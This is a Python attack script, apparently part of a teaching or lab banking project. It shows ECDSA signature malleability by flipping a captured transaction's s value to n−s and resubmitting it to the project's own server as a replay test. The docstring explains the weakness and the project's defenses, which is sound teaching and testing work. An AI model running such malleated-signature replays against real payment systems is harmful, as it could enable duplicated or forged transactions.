"""
Signature malleability: for any valid ECDSA signature (r, s), the
pair (r, n-s) is ALSO a valid signature for the exact same message
and key, because verification only ever uses s through s^-1 and
the curve is symmetric under y -> -y.

This doesn't let an attacker steal funds or change the message, but
it does let them produce a second, different-looking valid signature
for a transaction they merely observed -- which breaks any logic
that uses "have we seen this (message, signature) pair before" as
its replay defense (ours uses sequence numbers instead, precisely
to avoid this trap, but we also enforce the low-s rule defensively).

Usage:
    python -m attacks.malleability traffic.jsonl --victim alice
"""

import argparse
import json
from pathlib import Path

import requests

import sys
sys.path.insert(0, str(Path(__file__).resolve().parent.parent))
from ecc.curve import N
from bank import settings

SERVER = settings.URL


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("traffic_file")
    ap.add_argument("--victim", required=True)
    args = ap.parse_args()

    entries = [json.loads(l) for l in Path(args.traffic_file).read_text().splitlines() if l.strip()]
    victim_entries = [e for e in entries if e["sender"] == args.victim]
    if not victim_entries:
        print("No captured transactions for that sender.")
        return

    captured = dict(victim_entries[0])
    s = int(captured["s"], 16)
    s_prime = (N - s) % N
    print(f"[*] Original s = {hex(s)}")
    print(f"[*] Malleated s' = n - s = {hex(s_prime)} (mathematically also valid)")
    captured["s"] = hex(s_prime)

    print("[*] Submitting the malleated signature with the SAME seq (so this also")
    print("    doubles as a replay check once malleated):")
    resp = requests.post(f"{SERVER}/transfer", json=captured)
    print(json.dumps(resp.json(), indent=2))


if __name__ == "__main__":
    main()
